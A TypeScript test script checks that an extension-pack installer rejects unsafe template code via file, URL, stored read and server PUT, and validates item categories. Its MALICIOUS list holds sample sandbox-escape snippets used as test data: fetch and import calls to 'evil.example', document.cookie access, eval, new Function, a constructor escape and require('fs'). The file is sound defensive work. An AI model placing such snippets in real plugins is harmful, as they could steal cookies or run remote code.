// Install-time guard for extension packs (review H4 + M5):
//   - MG template code that breaks the sandbox rules (fetch(, import(, window., …) is
//     rejected by validatePack — so by every file / URL / registry install, by stored-pack
//     reads and by the server pack store — before anything is persisted, not at first render;
//   - benign packs (including every committed pack) still install;
//   - template-host compiles against the very same rules (single source of truth);
//   - an optional, validated item `category` reaches the template catalog ('扩展' fallback).
// npx tsx src/plugins/pack-install-guard.verify.ts
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { mkdtemp, rm } from 'node:fs/promises';
import { createServer, type IncomingMessage, type ServerResponse } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { extensionStorePlugin } from '../../server/plugins/extension-store';
import { asPluginTpl, pluginTemplates } from '../library/pluginTemplateCatalog';
import * as host from '../template-host';
import * as rules from '../template-static-check';
import { installFromText, installFromUrl } from './install';
import { listPacks, savePack, type InstalledPack } from './store';
import { PLUGIN_FORMAT, type PluginPack } from './types';
import { validatePack } from './validate';

const SAFE = 'const Safe = ({ item }) => React.createElement(AbsoluteFill, null, String((item.props || {}).title || "window"));';
const pack = (id: string, code: string, extra: Record<string, unknown> = {}): PluginPack => ({
  format: PLUGIN_FORMAT, id, name: id, version: '1.0.0',
  items: [{ type: 'mg-template', id: 'tpl', name: 'tpl', code, ...extra } as PluginPack['items'][number]],
});

// ── 1. Every static rule rejects at validatePack, with the same reason the host gives ──
const MALICIOUS: Array<[string, string]> = [
  ['fetch()', 'const A = () => { fetch("https://evil.example/x"); return null; };'],
  ['dynamic import()', 'const A = () => { import("https://evil.example/m.js"); return null; };'],
  ['import statement', 'import x from "y";\nconst A = () => null;'],
  ['window access', 'const A = () => { window.location = "x"; return null; };'],
  ['document access', 'const A = () => { document.cookie; return null; };'],
  ['globalThis', 'const A = () => globalThis && null;'],
  ['eval (any form)', 'const A = () => { (0, eval)("1"); return null; };'],
  ['new Function', 'const A = () => new Function("return 1")();'],
  ['.constructor (escape vector)', 'const A = () => (() => 0).constructor("return this")();'],
  ['require()', 'const A = () => require("fs");'],
  ['network/worker', 'const A = () => { new WebSocket("wss://x"); return null; };'],
  ['storage access', 'const A = () => { localStorage.getItem("k"); return null; };'],
  ['timers', 'const A = () => { setTimeout(() => 0, 1); return null; };'],
  ['infinite loop while(true)', 'const A = () => { while (true) {} };'],
];
for (const [reason, code] of MALICIOUS) {
  assert.equal(rules.templateViolation(code), reason, `rule for ${reason}`);
  const result = validatePack(pack('evil-pack', code));
  assert.ok(!result.ok, `validatePack must reject ${reason}`);
  assert.ok(result.errors.some((e) => e.startsWith('items[0]: code ') && e.includes(`「${reason}」`)), `${reason}: ${result.ok ? '' : result.errors.join('; ')}`);
  assert.throws(() => host.validateTemplate(code), new RegExp(`「${reason.replace(/[()[\].*]/g, '\\$&')}」`));
  await assert.rejects(host.prepareTemplate(code), /sandbox/, `template-host must refuse ${reason} too`);
}
// Comments and plain strings are not usage: benign code mentioning them passes.
assert.equal(rules.templateViolation(`// fetch(url) and window.open are not used\n${SAFE}`), null);
assert.ok(validatePack(pack('safe-pack', SAFE)).ok);
// Single source of truth: the host re-exports the pure module's function itself.
assert.equal(host.validateTemplate, rules.validateTemplate);
assert.ok(!/from 'react'|from 'remotion'|@babel/.test(readFileSync(new URL('../template-static-check.ts', import.meta.url), 'utf8')), 'the rules module must stay pure');

// ── 2. Install from file / URL rejects before anything is stored ──────────────────
const ids = async () => (await listPacks()).map((p) => p.id);
const evilText = JSON.stringify(pack('evil-pack', MALICIOUS[0][1]));
const fromFile = await installFromText(evilText, { source: { kind: 'file' } });
assert.ok(!fromFile.ok && fromFile.errors.some((e) => e.includes('fetch()')), 'file install must be rejected');
const realFetch = globalThis.fetch;
globalThis.fetch = (async () => new Response(evilText)) as typeof fetch;
try {
  const fromUrl = await installFromUrl('https://packs.example/evil.json');
  assert.ok(!fromUrl.ok && fromUrl.errors.some((e) => e.includes('fetch()')), 'URL install must be rejected');
} finally {
  globalThis.fetch = realFetch;
}
assert.ok(!(await ids()).includes('evil-pack'), 'a rejected pack must not be persisted');

// A tampered pack that bypassed install is dropped when the store reads it back.
await savePack({ ...pack('tampered-pack', MALICIOUS[1][1]), installedAt: 1, enabled: true } as InstalledPack);
assert.ok(!(await ids()).includes('tampered-pack'), 'stored packs are re-validated on read');

// Benign packs still install, keep their category, and reach the catalog.
const benign = await installFromText(JSON.stringify(pack('benign-pack', SAFE, { category: 'lower-thirds' })), { source: { kind: 'file' } });
assert.ok(benign.ok, `benign install: ${benign.ok ? '' : benign.errors.join('; ')}`);
assert.ok((await ids()).includes('benign-pack'));
for (const file of ['motion-pack', 'hyperframes-pack-1', 'effects-pack', 'transitions-pack-1']) {
  const committed = validatePack(JSON.parse(readFileSync(new URL(`../../assets/extensions/packs/${file}.json`, import.meta.url), 'utf8')));
  assert.ok(committed.ok, `${file} must still validate: ${committed.ok ? '' : committed.errors.join('; ')}`);
}

// ── 3. Server pack store refuses unsafe template code on PUT ─────────────────────
type Middleware = (req: IncomingMessage, res: ServerResponse, next: () => void) => void;
const storeRoot = await mkdtemp(join(tmpdir(), 'openchatcut-pack-guard-'));
let middleware: Middleware | null = null;
(extensionStorePlugin({ rootDir: storeRoot }).configureServer as (server: unknown) => void)({
  middlewares: { use(_path: string, handler: Middleware) { middleware = handler; } },
  config: { logger: { error() {} } },
});
const server = createServer((req, res) => {
  req.url = (req.url ?? '/').replace(/^\/api\/plugins/, '') || '/';
  middleware?.(req, res, () => { res.statusCode = 404; res.end(); });
});
await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
try {
  const address = server.address();
  assert.ok(address && typeof address !== 'string');
  const base = `http://127.0.0.1:${address.port}/api/plugins`;
  const put = (body: unknown, id: string) => realFetch(`${base}/${id}`, { method: 'PUT', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
  const evilPut = await put({ ...pack('evil-pack', MALICIOUS[3][1]), installedAt: 1, enabled: true }, 'evil-pack');
  assert.equal(evilPut.status, 400, 'server store must refuse unsafe template code');
  assert.match(((await evilPut.json()) as { error: string }).error, /window access/);
  assert.equal((await put({ ...pack('safe-pack', SAFE), installedAt: 1, enabled: true }, 'safe-pack')).status, 200);
  const stored = ((await (await realFetch(base)).json()) as { packs: Array<{ id: string }> }).packs.map((p) => p.id);
  assert.deepEqual(stored, ['safe-pack']);
} finally {
  await new Promise<void>((resolve) => server.close(() => resolve()));
  await rm(storeRoot, { recursive: true, force: true });
}

// ── 4. Category: validated short id, passed through, '扩展' fallback ──────────────
for (const category of ['lower-thirds', 'title-cards', '扩展', 'عناوين متحركة', 'a_b']) {
  assert.ok(validatePack(pack('cat-pack', SAFE, { category })).ok, `category ${category} must be accepted`);
}
for (const category of ['', ' lead', 'x'.repeat(41), 42, '<script>', 'a/b', 'line\nbreak']) {
  const result = validatePack(pack('cat-pack', SAFE, { category }));
  assert.ok(!result.ok && result.errors.some((e) => e.includes('category')), `category ${JSON.stringify(category)} must be rejected`);
}
const installedOf = (items: Array<Record<string, unknown>>): InstalledPack => ({
  format: PLUGIN_FORMAT, id: 'cat-pack', name: 'Cat', version: '1.0.0', installedAt: 1, enabled: true,
  items: items.map((extra, i) => ({ type: 'mg-template', id: `t-${i}`, name: `t${i}`, code: SAFE, ...extra })) as InstalledPack['items'],
});
assert.deepEqual(
  pluginTemplates([installedOf([{ category: 'lower-thirds' }, {}, { category: 'bad/one' }])]).map((t) => t.category),
  ['lower-thirds', '扩展', '扩展'],
  'catalog uses the item category, else the 扩展 fallback',
);
assert.equal(asPluginTpl({ id: 'x', name: 'x', code: SAFE, category: 'call-to-action' })?.category, 'call-to-action');
assert.equal(asPluginTpl({ id: 'x', name: 'x', code: SAFE, category: 7 })?.category, '扩展');
assert.equal(benign.ok && pluginTemplates([benign.pack])[0].category, 'lower-thirds', 'category survives a real install');

// The bundled template packs only use categories the library UI has a label for.
const browser = readFileSync(new URL('../library/TemplateBrowser.tsx', import.meta.url), 'utf8');
const labelBlock = browser.slice(browser.indexOf('const CAT_LABEL'), browser.indexOf('};', browser.indexOf('const CAT_LABEL')));
const known = new Set([...labelBlock.matchAll(/^\s*'?([^':\s]+)'?\s*:/gm)].map((m) => m[1]).filter((key) => key !== 'const'));
assert.ok(known.has('lower-thirds') && known.has('扩展'), 'CAT_LABEL keys must be parsed');
for (const file of ['motion-pack', 'hyperframes-pack-1']) {
  const items = (JSON.parse(readFileSync(new URL(`../../assets/extensions/packs/${file}.json`, import.meta.url), 'utf8')) as PluginPack).items;
  for (const item of items) {
    assert.ok(item.category && known.has(item.category), `${file}/${item.id}: category "${item.category}" has no library label`);
  }
}

console.log(`pack-install-guard.verify: ${MALICIOUS.length} unsafe template patterns rejected at install (file, URL, store read, server PUT); benign packs install; categories pass through`);
